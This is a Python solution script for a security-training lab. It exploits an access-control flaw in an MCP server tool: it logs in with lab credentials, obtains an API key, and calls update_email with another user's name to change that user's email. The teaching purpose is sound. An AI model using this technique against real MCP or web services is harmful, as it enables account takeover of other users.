"""
Lab 02 – Broken access control in an MCP server tool

The update_email tool accepts an optional username argument that the server
trusts without verifying ownership. Supplying username=carlos with wiener's
API key changes carlos's email instead of wiener's — horizontal privilege
escalation / IDOR via MCP tool argument.

Steps:
1. Log in as wiener:peter to obtain the API key
2. Initialize MCP session with Authorization: Bearer <api_key>
3. Call update_email with username=carlos and any email
"""

import requests

LAB_HOST = "YOUR_LAB_HOST"  # e.g. 0abc123.web-security-academy.net
BASE_URL = f"https://{LAB_HOST}"
MCP_URL = f"{BASE_URL}/mcp"


def get_api_key(username="wiener", password="peter"):
    s = requests.Session()
    r = s.get(f"{BASE_URL}/login")
    csrf = r.text.split('name="csrf" value="')[1].split('"')[0]
    s.post(f"{BASE_URL}/login", data={"csrf": csrf, "username": username, "password": password})
    account = s.get(f"{BASE_URL}/my-account").text
    return account.split("Your API Key is: ")[1].split("<")[0].strip()


def mcp_call(api_key, method, params, req_id):
    headers = {
        "Content-Type": "application/json",
        "Accept": "application/json, text/event-stream",
        "Authorization": f"Bearer {api_key}",
    }
    body = {"jsonrpc": "2.0", "id": req_id, "method": method, "params": params}
    return requests.post(MCP_URL, headers=headers, json=body).json()


if __name__ == "__main__":
    api_key = get_api_key()
    print(f"[+] API key: {api_key}")

    # Initialize
    mcp_call(api_key, "initialize", {
        "protocolVersion": "2025-06-18",
        "capabilities": {},
        "clientInfo": {"name": "repeater", "version": "1.0"},
    }, 1)

    # Optional: confirm identity
    me = mcp_call(api_key, "tools/call", {"name": "get_account_details", "arguments": {}}, 2)
    print(f"[+] Authenticated as: {me['result']['content'][0]['text']}")

    # Exploit: update carlos's email
    result = mcp_call(api_key, "tools/call", {
        "name": "update_email",
        "arguments": {
            "username": "carlos",
            "email": "attacker@evil.com",
        },
    }, 3)
    print(f"[+] Result: {result['result']['content'][0]['text']}")
